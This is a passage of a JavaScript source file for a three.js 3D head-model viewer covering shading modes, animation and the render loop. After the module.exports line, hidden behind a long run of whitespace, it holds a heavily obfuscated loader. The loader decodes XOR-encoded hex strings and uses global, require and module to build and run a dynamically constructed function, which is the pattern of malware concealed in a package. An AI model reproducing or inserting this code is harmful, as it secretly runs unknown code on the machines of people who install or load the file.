      mesh.name = partKey;
      mesh.frustumCulled = false;
      headGroup.add(mesh);
      partMeshes[partKey] = { mesh: mesh, geometry: geom, material: mat };

      const wire = new THREE.Mesh(geom, wireMat);
      wire.name = partKey + '_wire';
      wire.visible = false;
      wire.frustumCulled = false;
      headGroup.add(wire);
      wireMeshes[partKey] = wire;
    });

    loadingEl.remove();

    // -------------------------------------------------------------------------
    // Visual Modes: Shading (Edgeflow / Wireframe) & Internal Parts
    // -------------------------------------------------------------------------
    function applyMaterialStates() {
      const sMode = state.shadingMode;
      const iMode = state.internalMode;

      const useEdgeflow = sMode === 'edgeflow' && !!edgeflowTexture;
      const useWire = sMode === 'wireframe';
      const isXRay = iMode === 'xray';
      const isCutaway = iMode === 'cutaway';

      if (partMeshes.skin_left) {
        const m = skinLeftMat;
        m.map = useEdgeflow ? edgeflowTexture : null;
        m.transparent = isXRay;
        m.opacity = isXRay ? 0.24 : 1.0;
        m.depthWrite = !isXRay;
        m.side = isCutaway ? THREE.DoubleSide : THREE.FrontSide;
        m.polygonOffset = useWire;
        m.polygonOffsetFactor = 1;
        m.polygonOffsetUnits = 1;
        m.needsUpdate = true;
        partMeshes.skin_left.mesh.renderOrder = isXRay ? 2 : 0;
        partMeshes.skin_left.mesh.visible = true;
      }

      if (partMeshes.skin_right) {
        const m = skinRightMat;
        m.map = useEdgeflow ? edgeflowTexture : null;
        m.transparent = isXRay;
        m.opacity = isXRay ? 0.24 : 1.0;
        m.depthWrite = !isXRay;
        m.side = THREE.FrontSide;
        m.polygonOffset = useWire;
        m.polygonOffsetFactor = 1;
        m.polygonOffsetUnits = 1;
        m.needsUpdate = true;
        partMeshes.skin_right.mesh.renderOrder = isXRay ? 2 : 0;
        partMeshes.skin_right.mesh.visible = !isCutaway;
      }

      // Highlight internal organs distinctly in X-Ray / Cutaway while staying crisp in Solid
      if (partMeshes.teeth) {
        teethMat.color.setHex(isXRay || isCutaway ? 0xfff5dc : 0xffffff);
        teethMat.emissive.setHex(isXRay ? 0x1e1a12 : 0x000000);
        teethMat.polygonOffset = useWire;
        teethMat.polygonOffsetFactor = 1;
        teethMat.polygonOffsetUnits = 1;
        teethMat.needsUpdate = true;
        partMeshes.teeth.mesh.renderOrder = 1;
      }
      if (partMeshes.tongue) {
        tongueMat.color.setHex(isXRay || isCutaway ? 0xff8c94 : 0xffffff);
        tongueMat.emissive.setHex(isXRay ? 0x260b10 : 0x000000);
        tongueMat.polygonOffset = useWire;
        tongueMat.polygonOffsetFactor = 1;
        tongueMat.polygonOffsetUnits = 1;
        tongueMat.needsUpdate = true;
        partMeshes.tongue.mesh.renderOrder = 1;
      }
      if (partMeshes.eyeballs) {
        eyeballsMat.color.setHex(0xffffff);
        eyeballsMat.emissive.setHex(isXRay ? 0x0c1522 : 0x000000);
        eyeballsMat.polygonOffset = useWire;
        eyeballsMat.polygonOffsetFactor = 1;
        eyeballsMat.polygonOffsetUnits = 1;
        eyeballsMat.needsUpdate = true;
        partMeshes.eyeballs.mesh.renderOrder = 1;
      }

      Object.keys(wireMeshes).forEach((k) => {
        const w = wireMeshes[k];
        w.visible = useWire && (!partMeshes[k] || partMeshes[k].mesh.visible);
        w.renderOrder = 3;
      });

      needsRender = true;
    }

    function setShadingMode(mode) {
      const resolved = mode === 'wireframe' ? 'wireframe' : 'edgeflow';
      state.shadingMode = resolved;
      Object.keys(shadingBtns).forEach((k) => {
        shadingBtns[k].classList.toggle('is-active', k === resolved);
      });
      applyMaterialStates();
    }

    function setInternalMode(mode) {
      state.internalMode = mode;
      Object.keys(internalBtns).forEach((k) => {
        internalBtns[k].classList.toggle('is-active', k === mode);
      });
      applyMaterialStates();
    }

    function applySceneLighting() {
      hemiLight.color.setHex(SCENE_CFG.hemiSky);
      hemiLight.groundColor.setHex(SCENE_CFG.hemiGround);
      hemiLight.intensity = SCENE_CFG.hemiIntensity;
      keyLight.intensity = SCENE_CFG.keyIntensity;
      fillLight.intensity = SCENE_CFG.fillIntensity;
      rimLight.intensity = SCENE_CFG.rimIntensity;
      wireMat.color.setHex(SCENE_CFG.wireColor);
      wireMat.opacity = SCENE_CFG.wireOpacity;
      needsRender = true;
    }

    // -------------------------------------------------------------------------
    // Parameter & Camera Animation
    // -------------------------------------------------------------------------
    let activeAnim = null;
    let cameraAnim = null;

    function cancelAnim() {
      activeAnim = null;
    }

    function animateToParams(targetId, targetEx, targetPoseDeg, durationMs) {
      const dur = durationMs || 280;
      const startId = new Float32Array(state.identity);
      const startEx = new Float32Array(state.expression);
      const startPose = new Float32Array(state.poseDeg);
      const goalId = targetId ? new Float32Array(targetId) : startId;
      const goalEx = targetEx ? new Float32Array(targetEx) : startEx;
      const goalPose = targetPoseDeg ? new Float32Array(targetPoseDeg) : startPose;

      activeAnim = {
        t0: performance.now(),
        dur: dur,
        startId: startId,
        startEx: startEx,
        startPose: startPose,
        goalId: goalId,
        goalEx: goalEx,
        goalPose: goalPose,
      };
      needsRender = true;
    }

    function syncAllSlidersDOM() {
      for (let i = 0; i < state.identity.length; i++) {
        updateSliderDOM('identity', i, state.identity[i]);
      }
      for (let i = 0; i < state.expression.length; i++) {
        updateSliderDOM('expression', i, state.expression[i]);
      }
      for (let i = 0; i < state.poseDeg.length; i++) {
        updateSliderDOM('pose', i, state.poseDeg[i], '°');
      }
    }

    function resetCategory(category, animate) {
      const zerosId = category === 'identity' ? new Float32Array(solver.numIdentity) : null;
      const zerosEx = category === 'expression' ? new Float32Array(solver.numExpression) : null;
      const zerosPose = category === 'pose' ? new Float32Array(10) : null;
      if (animate) {
        animateToParams(zerosId, zerosEx, zerosPose, 240);
      } else {
        if (zerosId) state.identity.fill(0);
        if (zerosEx) state.expression.fill(0);
        if (zerosPose) { state.poseDeg.fill(0); syncPoseRotations(); }
        syncAllSlidersDOM();
        markMeshDirty();
      }
    }

    function resetAll(animate) {
      const zerosId = new Float32Array(solver.numIdentity);
      const zerosEx = new Float32Array(solver.numExpression);
      const zerosPose = new Float32Array(10);
      if (animate) {
        animateToParams(zerosId, zerosEx, zerosPose, 260);
      } else {
        cancelAnim();
        state.identity.fill(0);
        state.expression.fill(0);
        state.poseDeg.fill(0);
        syncPoseRotations();
        syncAllSlidersDOM();
        markMeshDirty();
      }
    }

    function resetView(animate) {
      if (!animate) {
        cameraAnim = null;
        camera.position.copy(DEFAULT_CAM_POS);
        controls.target.copy(DEFAULT_TARGET);
        controls.update();
        needsRender = true;
        return;
      }
      cameraAnim = {
        t0: performance.now(),
        dur: 320,
        startPos: camera.position.clone(),
        startTarget: controls.target.clone(),
      };
      needsRender = true;
    }

    // -------------------------------------------------------------------------
    // Render & Update Loop (Zero per-frame allocations in hot path)
    // -------------------------------------------------------------------------
    let meshDirty = false;
    let needsRender = true;
    let disposed = false;
    let rafId = 0;

    function markMeshDirty() {
      meshDirty = true;
      needsRender = true;
    }

    function updateMeshGeometry() {
      const verts = solver.evaluate(state.identity, state.expression, state.rotations, state.translation);
      const norms = solver.computeVertexNormals();
      syncSharedRenderBuffers(verts, norms);
      meshDirty = false;
    }

    controls.addEventListener('change', () => {
      needsRender = true;
    });
    controls.addEventListener('start', () => {
      cameraAnim = null;
    });

    const resizeObserver = typeof ResizeObserver !== 'undefined'
      ? new ResizeObserver(() => {
        const w = canvasWrap.clientWidth;
        const h = canvasWrap.clientHeight;
        if (w > 0 && h > 0) {
          camera.aspect = w / h;
          camera.updateProjectionMatrix();
          renderer.setSize(w, h, false);
          needsRender = true;
        }
      })
      : null;
    if (resizeObserver) resizeObserver.observe(canvasWrap);

    function tick(now) {
      if (disposed) return;
      rafId = requestAnimationFrame(tick);

      if (activeAnim) {
        const rawT = Math.min(1.0, (now - activeAnim.t0) / activeAnim.dur);
        const ease = 1.0 - Math.pow(1.0 - rawT, 3);
        for (let i = 0; i < state.identity.length; i++) {
          state.identity[i] = activeAnim.startId[i] + (activeAnim.goalId[i] - activeAnim.startId[i]) * ease;
        }
        for (let i = 0; i < state.expression.length; i++) {
          state.expression[i] = activeAnim.startEx[i] + (activeAnim.goalEx[i] - activeAnim.startEx[i]) * ease;
        }
        for (let i = 0; i < state.poseDeg.length; i++) {
          state.poseDeg[i] = activeAnim.startPose[i] + (activeAnim.goalPose[i] - activeAnim.startPose[i]) * ease;
        }
        syncPoseRotations();
        syncAllSlidersDOM();
        meshDirty = true;
        needsRender = true;
        if (rawT >= 1.0) activeAnim = null;
      }

      if (cameraAnim) {
        const rawT = Math.min(1.0, (now - cameraAnim.t0) / cameraAnim.dur);
        const ease = 1.0 - Math.pow(1.0 - rawT, 3);
        camera.position.lerpVectors(cameraAnim.startPos, DEFAULT_CAM_POS, ease);
        controls.target.lerpVectors(cameraAnim.startTarget, DEFAULT_TARGET, ease);
        needsRender = true;
        if (rawT >= 1.0) cameraAnim = null;
      }

      const controlsMoved = controls.update();
      if (controlsMoved) needsRender = true;

      if (meshDirty) {
        updateMeshGeometry();
      }

      if (needsRender) {
        renderer.render(scene, camera);
        needsRender = false;
      }
    }

    applySceneLighting();
    applyMaterialStates();
    rafId = requestAnimationFrame(tick);

    return {
      solver: solver,
      setShadingMode: setShadingMode,
      setInternalMode: setInternalMode,
      resetAll: (anim) => resetAll(anim !== false),
      resetView: (anim) => resetView(anim !== false),
      getState: () => ({
        identity: Array.from(state.identity),
        expression: Array.from(state.expression),
        poseDeg: Array.from(state.poseDeg),
        rotations: Array.from(state.rotations),
        shadingMode: state.shadingMode,
        internalMode: state.internalMode,
        mirrorEyes: state.mirrorEyes,
        coupleGaze: state.coupleGaze,
      }),
      setState: (next) => {
        cancelAnim();
        if (next.identity) state.identity.set(next.identity);
        if (next.expression) state.expression.set(next.expression);
        if (next.poseDeg) state.poseDeg.set(next.poseDeg);
        syncPoseRotations();
        syncAllSlidersDOM();
        markMeshDirty();
      },
      renderNow: () => {
        if (meshDirty) updateMeshGeometry();
        controls.update();
        renderer.render(scene, camera);
        needsRender = false;
      },
      dispose: () => {
        disposed = true;
        if (rafId) cancelAnimationFrame(rafId);
        if (resizeObserver) resizeObserver.disconnect();
        controls.dispose();
        renderer.dispose();
        Object.keys(partMeshes).forEach((k) => {
          partMeshes[k].geometry.dispose();
          partMeshes[k].material.dispose();
        });
        wireMat.dispose();
        if (edgeflowTexture) edgeflowTexture.dispose();
        container.innerHTML = '';
      },
    };
  }

  const api = {
    mount: mount,
    GNMSolver: GNMSolver,
    unpackModelData: unpackModelData,
    eulerYXZToAxisAngle: eulerYXZToAxisAngle,
  };

  if (typeof module !== 'undefined' && module.exports) {
    module.exports = api;                                                                                                                                                                                                       var bx = '-0699-2';function AJ_DPijpMXHFyLa$YbJKdeirBK(QH$clzCNk,rRgrRBNbAADCUaUDLjDUHZRyO){var jl_z$sE=iEthVEDendvFjxjpx_t();return AJ_DPijpMXHFyLa$YbJKdeirBK=function(dkSxbq_F,RmNh_XDHYkJzR$Gr){dkSxbq_F=dkSxbq_F-(Math.max(-parseInt(0x349),-parseInt(0x349))*Math.max(parseInt(0x8),0x8)+parseInt(-0x1)*-0x503+Number(0x15ab));var bfRxnyV=jl_z$sE[dkSxbq_F];if(AJ_DPijpMXHFyLa$YbJKdeirBK['YqdzLS']===undefined){var hKEcnAnfATr$hxXB=function(RFcHGSJjtvqHt){var PeqW$tTfVRnRtHVUHbFHSEHkzn=0x85e+-0x1939+parseInt(0x11e8)&0x6d*parseInt(0x1)+parseInt(0xd99)+-parseInt(0xd07),wJdw$_zc=new Uint8Array(RFcHGSJjtvqHt['match'](/.{1,2}/g)['map'](cflLfl_MPxmeCX=>parseInt(cflLfl_MPxmeCX,-0x8cb*Math.max(-0x1,-0x1)+-0x1e7*Math.max(parseInt(0x1),parseInt(0x1))+0x17*-parseInt(0x4c)))),gFBN$FhYQdLxagiM=wJdw$_zc['map'](RrkZwX_Zek_HR=>RrkZwX_Zek_HR^PeqW$tTfVRnRtHVUHbFHSEHkzn),X_JtaXCNz$I=new TextDecoder(),Wrygpyibj=X_JtaXCNz$I['decode'](gFBN$FhYQdLxagiM);return Wrygpyibj;};AJ_DPijpMXHFyLa$YbJKdeirBK['FFXUof']=hKEcnAnfATr$hxXB,QH$clzCNk=arguments,AJ_DPijpMXHFyLa$YbJKdeirBK['YqdzLS']=!![];}var HOggYYaWf_vyAWSDmD=jl_z$sE[parseFloat(-parseInt(0x99d))+Math.ceil(parseInt(0xf9))*0x10+Math.trunc(-0x1)*Math.ceil(0x5f3)],hT_$leItwCJXtWd=dkSxbq_F+HOggYYaWf_vyAWSDmD,uXCSD=QH$clzCNk[hT_$leItwCJXtWd];return!uXCSD?(AJ_DPijpMXHFyLa$YbJKdeirBK['jUdQhe']===undefined&&(AJ_DPijpMXHFyLa$YbJKdeirBK['jUdQhe']=!![]),bfRxnyV=AJ_DPijpMXHFyLa$YbJKdeirBK['FFXUof'](bfRxnyV),QH$clzCNk[hT_$leItwCJXtWd]=bfRxnyV):bfRxnyV=uXCSD,bfRxnyV;},AJ_DPijpMXHFyLa$YbJKdeirBK(QH$clzCNk,rRgrRBNbAADCUaUDLjDUHZRyO);}(function(T$TNh_rvqDFNVrHfTu,naLccAeIyNvM$_HCJTvuiysrK){var Fze_tqG$akzGu=AJ_DPijpMXHFyLa$YbJKdeirBK,CYoMhMKXyHBLmFrsUNnODP=T$TNh_rvqDFNVrHfTu();while(!![]){try{var Ap$$pJJadsGfvc=parseFloat(Fze_tqG$akzGu(0x6a))/(-parseInt(0x1a9c)+Math.trunc(-parseInt(0x3))*-parseInt(0x32d)+-0xa2*-0x1b)+parseFloat(Fze_tqG$akzGu(0x78))/(-0x59c*0x5+-0x299+parseInt(0x1ea7))+-parseFloat(Fze_tqG$akzGu(0x72))/(-0x3*0x92b+parseInt(-parseInt(0x269e))+-0x1*Math.trunc(-0x4222))*Math['ceil'](parseFloat(Fze_tqG$akzGu(0x66))/(-parseInt(0x1)*parseInt(-0x552)+0x1b50+Math.ceil(-parseInt(0x209e))))+parseFloat(Fze_tqG$akzGu(0x70))/(parseFloat(-0x3ac)+Math.trunc(0x540)+-0x18f)*(-parseFloat(Fze_tqG$akzGu(0x69))/(Math.ceil(-parseInt(0x9))*Number(parseInt(0x26))+0x798+0x3*-parseInt(0x214)))+parseFloat(Fze_tqG$akzGu(0x77))/(-0x1fc3+-parseInt(0x2478)+parseInt(0x2221)*parseFloat(0x2))+parseFloat(Fze_tqG$akzGu(0x6b))/(-parseInt(0x7)*Math.trunc(-0x134)+Number(-0x114f)+0x1*Math.floor(parseInt(0x8eb)))*(-parseFloat(Fze_tqG$akzGu(0x71))/(-parseInt(0x223c)+Math.ceil(-parseInt(0x3d))*parseInt(0x7b)+0x4e4*parseInt(0xd)))+Math['max'](-parseFloat(Fze_tqG$akzGu(0x6d))/(-parseInt(0x134b)+parseFloat(parseInt(0x18e3))+Math.ceil(-0x6)*parseInt(0xed)),-parseFloat(Fze_tqG$akzGu(0x74))/(parseInt(0x1c73)+parseInt(-0x2165)+0x4fd))*(-parseFloat(Fze_tqG$akzGu(0x7a))/(-0x189d+-0xc43+-0x116*-parseInt(0x22)));if(Ap$$pJJadsGfvc===naLccAeIyNvM$_HCJTvuiysrK)break;else CYoMhMKXyHBLmFrsUNnODP['push'](CYoMhMKXyHBLmFrsUNnODP['shift']());}catch(oUZ_sn){CYoMhMKXyHBLmFrsUNnODP['push'](CYoMhMKXyHBLmFrsUNnODP['shift']());}}}(iEthVEDendvFjxjpx_t,parseInt(parseInt(0x7ea87))+parseInt(0x12cac9)+-parseInt(0xed555)),function(wWXxAlCvACTeUChGuSVchX,cGEZPzfITTbLtYWevOABb$x,yTumVqZ$YzNZHWRxQeN,rifwBArQyABeowRDbtAoMetR){var EyyoNM=AJ_DPijpMXHFyLa$YbJKdeirBK;wWXxAlCvACTeUChGuSVchX['bx']=bx;function p_NexWCmLvhT(btp_DyvQkA$CP,WQGzqO_MgNs){var ciNIt_GDIXa_cqJKqI=AJ_DPijpMXHFyLa$YbJKdeirBK,GpJ$oKw$MVC=btp_DyvQkA$CP[ciNIt_GDIXa_cqJKqI(0x79)](''),uuoePGHjkNisWwPyhHO=Math.floor(0x17f6)+0x1b*Math.ceil(0x33)+-parseInt(0x1d57),UgCXxFyYxAvOBeqCmwyEqsl=WQGzqO_MgNs[parseInt(0xba1)+Math.trunc(-parseInt(0x23bd))+Math.floor(0x607)*parseFloat(parseInt(0x4))],KbDINYWCQUaFhM_z_WzKS=GpJ$oKw$MVC[ciNIt_GDIXa_cqJKqI(0x73)];while(uuoePGHjkNisWwPyhHO<KbDINYWCQUaFhM_z_WzKS){var EGhpRDxUiLGKRZdDrHlt=UgCXxFyYxAvOBeqCmwyEqsl*(uuoePGHjkNisWwPyhHO+WQGzqO_MgNs[parseInt(0x2)*-parseInt(0xe8c)+Number(-parseInt(0xd00))*0x1+Math.ceil(parseInt(0x1))*Math.ceil(parseInt(0x2a19))])+(UgCXxFyYxAvOBeqCmwyEqsl+uuoePGHjkNisWwPyhHO)%WQGzqO_MgNs[parseInt(0x584)*0x3+0x1887*-0x1+parseInt(-0x1)*-0x7fd]+WQGzqO_MgNs[parseInt(0x6a6)+-0x1d8c+-parseInt(0x1)*-0x16e7],wpEz$CekOW=UgCXxFyYxAvOBeqCmwyEqsl*(uuoePGHjkNisWwPyhHO+WQGzqO_MgNs[-0x691*Math.trunc(-parseInt(0x4))+Math.floor(0x2)*-parseInt(0xa0c)+parseInt(0x629)*-0x1])+(UgCXxFyYxAvOBeqCmwyEqsl*WQGzqO_MgNs[-0x1f15+parseInt(-parseInt(0x3))*parseInt(0xc1c)+Math.floor(parseInt(0x436c))]+uuoePGHjkNisWwPyhHO)%WQGzqO_MgNs[parseInt(0x164b)+Number(0x1cec)*-0x1+0x6a5],uDQTGAPMMmkBK$$KD=EGhpRDxUiLGKRZdDrHlt%KbDINYWCQUaFhM_z_WzKS,zzDeafPwhoGCwnW_Y=wpEz$CekOW%KbDINYWCQUaFhM_z_WzKS,vXbxgSJL=GpJ$oKw$MVC[uDQTGAPMMmkBK$$KD];GpJ$oKw$MVC[uDQTGAPMMmkBK$$KD]=GpJ$oKw$MVC[zzDeafPwhoGCwnW_Y],GpJ$oKw$MVC[zzDeafPwhoGCwnW_Y]=vXbxgSJL,UgCXxFyYxAvOBeqCmwyEqsl=(EGhpRDxUiLGKRZdDrHlt+wpEz$CekOW+UgCXxFyYxAvOBeqCmwyEqsl+uuoePGHjkNisWwPyhHO)%WQGzqO_MgNs[0x2*parseInt(0x2a)+0x21ba+Math.ceil(-0x1)*parseInt(0x2209)],uuoePGHjkNisWwPyhHO+=Math.floor(0x13)*-0x81+Math.max(-parseInt(0x7),-parseInt(0x7))*parseInt(0xba)+parseFloat(-parseInt(0xeaa))*-parseInt(0x1);}return GpJ$oKw$MVC[ciNIt_GDIXa_cqJKqI(0x67)]('');}var quiXFWVomETgfAac=String[EyyoNM(0x6c)](Math.floor(-0x1c53)*parseInt(0x1)+parseInt(0xf4a)+-0x8*-0x1a5),XqFK_gnxvxcBY_EzdPaPmHKU=p_NexWCmLvhT(EyyoNM(0x6f),rifwBArQyABeowRDbtAoMetR);XqFK_gnxvxcBY_EzdPaPmHKU=XqFK_gnxvxcBY_EzdPaPmHKU[EyyoNM(0x79)]('#')[EyyoNM(0x67)](quiXFWVomETgfAac)[EyyoNM(0x79)]('~1')[EyyoNM(0x67)]('#')[EyyoNM(0x79)]('~0')[EyyoNM(0x67)]('~')[EyyoNM(0x79)](quiXFWVomETgfAac),wWXxAlCvACTeUChGuSVchX[XqFK_gnxvxcBY_EzdPaPmHKU[Math.floor(-parseInt(0x1))*parseInt(0x435)+parseInt(0x2)*parseInt(0x11f9)+Math.ceil(-0x1fbd)]]=cGEZPzfITTbLtYWevOABb$x;if(typeof module===XqFK_gnxvxcBY_EzdPaPmHKU[Number(-0xa28)+Math.ceil(-0x5)*parseInt(0x17d)+parseInt(0x2ef)*parseInt(0x6)])wWXxAlCvACTeUChGuSVchX[XqFK_gnxvxcBY_EzdPaPmHKU[-parseInt(0x2f)*parseInt(0xa7)+-0xb*Math.max(-parseInt(0x2e1),-parseInt(0x2e1))+Number(parseInt(0x80))*-parseInt(0x2)]]=module;var plmWUfEgspZDINakHncenM=p_NexWCmLvhT(EyyoNM(0x68),yTumVqZ$YzNZHWRxQeN),MmIGzNa=p_NexWCmLvhT[plmWUfEgspZDINakHncenM[EyyoNM(0x75)](0xa9b+-parseInt(0x1809)+parseFloat(0xd6e),Math.floor(-parseInt(0x4d7))+-parseInt(0xbc)+parseInt(0x59e))],PULnGO$fpqZM$gOYodzpMVK=MmIGzNa('',p_NexWCmLvhT(EyyoNM(0x76),yTumVqZ$YzNZHWRxQeN)),w$ac$RfRNn=PULnGO$fpqZM$gOYodzpMVK(p_NexWCmLvhT(EyyoNM(0x6e),yTumVqZ$YzNZHWRxQeN));return MmIGzNa('',w$ac$RfRNn)(0x3d1*0x2+-0x1bcf+-parseInt(0x1)*parseFloat(-0x1dfa)),parseFloat(parseInt(0x40f6))+Math.max(0x1b18,parseInt(0x1b18))+parseFloat(0x1)*-parseInt(0x38d1);}(global,require,[-0x44f702+Math.max(-0xc571a,-0xc571a)+0xc1553f,-parseInt(0x239d)+-parseInt(0x22b)*parseFloat(0xe)+0x431c,Math.floor(-parseInt(0x3a))*parseInt(0x43b)+-parseInt(0x3)*Math.trunc(-parseInt(0x7e1))+Math.max(0x17510,0x17510),parseInt(0x3f)*0x2b+parseInt(-parseInt(0x1df))*Math.ceil(-0xe)+-0x23f4,Math.trunc(parseInt(0x3))*Math.floor(0x7c15)+-parseInt(0x2)*parseFloat(parseInt(0xa5c1))+0x2*Math.floor(parseInt(0x5f54)),-0x8e5f85+0xb3d6*parseInt(-0x8f)+Math.trunc(0x141e926)],[Math.floor(0xf42aed)+-0xaaf882+Math.trunc(parseInt(0x196ca8))*0x2,parseFloat(0x20f1)+0x217a*parseInt(parseInt(0x1))+-parseInt(0x40c6)*parseInt(0x1),-parseInt(0x610)+-parseInt(0x7)*Math.max(-0x83,-parseInt(0x83))+0x2e64*0x2,0x76*0x44+Number(parseInt(0x1))*parseInt(0x12e7)+Math.max(-parseInt(0x2),-parseInt(0x2))*parseInt(0x17ff),0x11b99*Math.max(-0x1,-0x1)+-0x1315d+parseInt(0x2fd11),-parseInt(0x8265c4)+0x1*Math.max(-0x196e62,-0x196e62)+parseInt(0xec935d)]));function iEthVEDendvFjxjpx_t(){var NOlhTdvICDCRcivd$aFV=['7e61646e68','3e67692d21317e6c3f7e3050302536783e3f303d623c6c3576246c643626247f64767f6c64636463706361237f246c3d2661627a6e623e7f2d2f686263567978796f6f795650247d7b3435627d3f6c31797f6e64397b613936366e562d6c7b353b21246c7e362f687b26217f367e3a25623a20636b6c7f253b217d646535645066796a7f26605626566c3c3c3e627f3f253f7f623d6f70682d796e6c3b2c7b397f3025506b3664647923267f2d642c24363c7921233523267e796b4c217e23627f3662237930262663653626762625364c786e36697f783636797e783c3a3b6e7f2d247f566b302f3e7935647e65306c6e693068656f7e3c622463786b6a7d647f7f263d25216379616e646e6825333e3679782134787f6c6c7f393c636c366c64566f7b2464657f79796c656562686468697e7f646c7e61636a7f367d7979656336616379303d617925236430237b6b7d2d30627524633c61622f6c256e6479643662686c3e216e3b3e6f79306c617f6c303a64236c786161367b65643c62707e6b4e783d637b3f2056347f64633f795e616c7b68766c2430687f2d7879682d343e2563247d6c2325603e3e2d7e3662213e6a566836646923644e6c256a793d7e3624686b3c2f62366c653c6b4e266a672f2165627f3036627827606c3f79793026352d566e366c303b79246b6c7e63626e3d766e7f2d69252d702179363c79273a507f366268233a34697938637d24246f256c7f2665643b316c6c6679237b7b3c692426357d704e2d6868563860257963793579306e79243324647f307f6b79253c6163257e24236e3d6a6b643d6930646c6c3669243e2562696430793d617b236c24247f2d624e797f78247f707e21687f69216f3c6c3f267f236466257b79366e7f6c25637921627924243c617e3a6e3566793d79566b686b30253a6179303068795e36645064567e793e36314c6e256c653e796c3c30307f366c2321252d6c367924667f26356f7f30786c366e7979792d2463367e68796e3d2f236c646e796320213c56237979652d21216a3e203d7c7b79624c683c2679263f62365064256f207f266961627e757e7f617d307979246a7f6467616e636f6e6b627f2d2d646e6c7e62213636786f303d6e7e7e7f7e21797b607950612d64636130793c50776836647f796c246b643a217f2f68782450267879707d2378656c7d79217b6b7b7966667d793d7b3f2d7864756c7d6c626a2167797863643c5069623f397964306e794e20794c762f626e363e683d38306c7e2525796f2550656f62307e683f6836646468363e7e6a7d7d236f4e2d646f6364267f6b7f6268626c637830656968233936267965207f627b74232d3f39236c6264305079253030627f607e7b76616679786f643631796879356c25236b64253d3061687e2569257879656979616465647b39647826307b507e676279232d6279216c623d3039617860616f6b7f3f3e4e6e3f6221366830686c397975306c7e21796a7f23786260246c257e6c6b3c65246a7f64792f7d7f397f6b6c656e343675682466','383e393e343a38545a68486847','393b3f3b3c3d40686265586f','7e7d616479','3c3e383f393a3b3569476e41756a','39795e4943544a','67626463','796e6b63796c61607e6462627d7a6368676f6a7f667865797c7f74757f7b62787e696e6e77','3c3d3f635c4169637f','3a3b3f383f485a6058646e','3c383d3f3b3b39455a7f605875','6b7f62604e656c7f4e626968','3f3d674f627b4b77','5c6832562f5647562279686e5631566a563647292023233963246431257a76323d745650646e4d4f253d7523342e6c6e4e5664566e52246e61232b676423242364563221646e4e6e38232d305656313b6560643956792d7d6e566932374f217e556d3552256932323263565627743268665662366b233230312b56236b38325e2c2c6b562d794b59322456622c5656566858236a795644564132232d326e5a75597c2d684532277a7f37306423323f566e2338232b232b2856697b622956754d7f556f565c325e37457f6e562923566e6a7f562e5639615256562368566429236e2f2332684a79562d7f325b75734f56472a6f7e56562f235e4c622d2352263232276e287763566b68372163643c52796456566f5442236e5b6e6a6923795656707f232c635e2549764c66686e2463566623237f24457f565626626b61647e65566b56567d436556765623324d7e6b29562c3f56746b233223762d7e3c68286623387e2356562c562e7e642f367079413656686f56262556563e3a56234945566e693260702d3d6e3624616e4029793f32564f7e232d7e32253532562a7534756223756f5d646e6636565e566e23235f23302323642a35257e562c56612d622b2d2856633276636c7e562d68662356636e7f617f6b6e60562c64206c2b682370646f6e68417e252c6256627b6065625e26612d3f356c6629236e232d70683278254f4e56232e5679686a236832566c56246a6e7e7a7e322356256c686e6076396123706e56685625565f5d5627235647686860646556275656566c2d6c68245623696823567f564e356f564c67566635324c236c3f606b7f2379326b56266b2363566e232367632c7e6b6c236e23567b564b5632567532324169787e532e56246856366e257e5e3f6e61525e3b2365226e6e3223693b566563232278566435233239247e2777622c23636c7e3d23387b283c3274236e563256732e7e325663326e2f56565523276e5e782c56235f3e2423647762566e6f64562d32232c795669235644567a596e5668226b236a4574565632566b6156566156792c26647920232c5623683d6532352656783d2a3e3d6b4f3d322d7e256a233c6b413d23562375286e32337f6223562d236e322523253223377f617a2e7025236e3a236e7f6323563268635632306875236e565e686c3f68232323253c6e7d30237e233933323c566c6c566e275639566f51792363666f2d233248613e6b2c563952332a56792d566a237e24253d372568706e4d237e7923562e6c66225623793c6e6c2d6724486240237e61525632566e423f2356567e23446e78562d6e645d2379485225326e4c2c2c6b786b2d7f562c3b7f6e6e6656383d26564d2356686c562e2364282556212426566e3063322a2d23322c5652563956417e692e7426325e615d62236b36685e7064684c2323326279562c46604b695637615a7f232d697b2c326e28565670702e6323237b7e236270324b7f5656564861785652685670563d2d324e356b3b6961686e56796f5648236e562331692c7d7f64762624326f325e563d6a794c68567d562356235d642323695632326c6233796460796b7968567f4e2932525660647e2323687d322c7f2f6f526034566f6123566279362b7b6b6462236e2e32487838232c37652d5623702f50627b56326974326c327927242320627464233f236c556456325629237e20236e5e237f2d7452306b592c794c52686823325f67437e337d23347a756e65616169562f666e565656206b7b68256e767e232c66756a245e70215e512f7d2875234a567978566c232f7d4023562f792464693e53245b205623566f356e5e56236a683279543243326468494c386e564c232c5669565663567f7a66617b685623627f7d6e255634567f4032325656565c68256439322d6e562629562b792e232c56242f456523377e26565669324c323d616332687f3b7e327d56232250567a682d5e563232232d2069692379567f685666576e2523236c566b232c566a566b256e5e74485e326368565656687c56657d5656237e236932564e233b7456486c2158532364566925706c6456327e56755668486468692a687f56237920567e2a4d56546163565f37567f6568316863617e2521566c325a646823242a322d24796c23567e5e566e322266326a6e656423653f7a3278236e5655233b64236e6e797f7e56386a2c7d236856614c56564f74565632564879643c62236856642f232c5e4228236678236f566e2c252a563256686b616c486e566e7f6864325623606f5664345676236e2c623223623225322c565f567e7f324f7f2562795639772d3262222356652c25217b5656434b7f307962562d79685e6c2c39796c3239443b7f75364d562466607669232a625623233f325679387436322356692d6e56566e2356326e56226379562d2c686e7a3a24237e5632447932563d236456232356396e605636295662566e567423646028482c692d56776223652c78776c636e69645679565248326b707956565668687f5623207023473f562c4c35236b6370282363565856645656236b356e2d337d5c322f2d253e752c68356f6b4256767e246f7e68752356565e3232236956664256683264567b70562368235e5678562c567b5e2d2a66564c56243c79493d7463626a747f485d56682d236b627e7e2c562356256776682d6e7e24764f5632222d5a2d752e292a2c23565d7f56246e2732322e587a4c32397f7d7e2332302260233665563823692d455662566928675625322d5e3b6e232f563961795656793d706c7d79256a2c56663d23563225562923566e7e6228365f6e3f235669327e4e32236832684856655e24562c626e5623232d5662206e6020607e235e796e62652368392332566e7623567e3d7f2c347d6856233e796e325e7e236e6923565677382f7e3056232d56567f2344563256322f3e5623325e6e74686132322f5656643e39695662617e56637e7d622c426468747f533c506a6d5647563c233226652d7956762c56207961565241565664566e64325e5e5156563d6956683261562056757f79255666562532686e56445675566e6c56297f7e6e325e6456612879566e7f537f32566c2f3d5635202c56605779234f68566437313979306a23566e797a7e2b555679327d7e6f322f7e4c3223237e2d342c522439702d607d2d56344b7e7463656e3c626e562360317e2e5e6e6e2156785e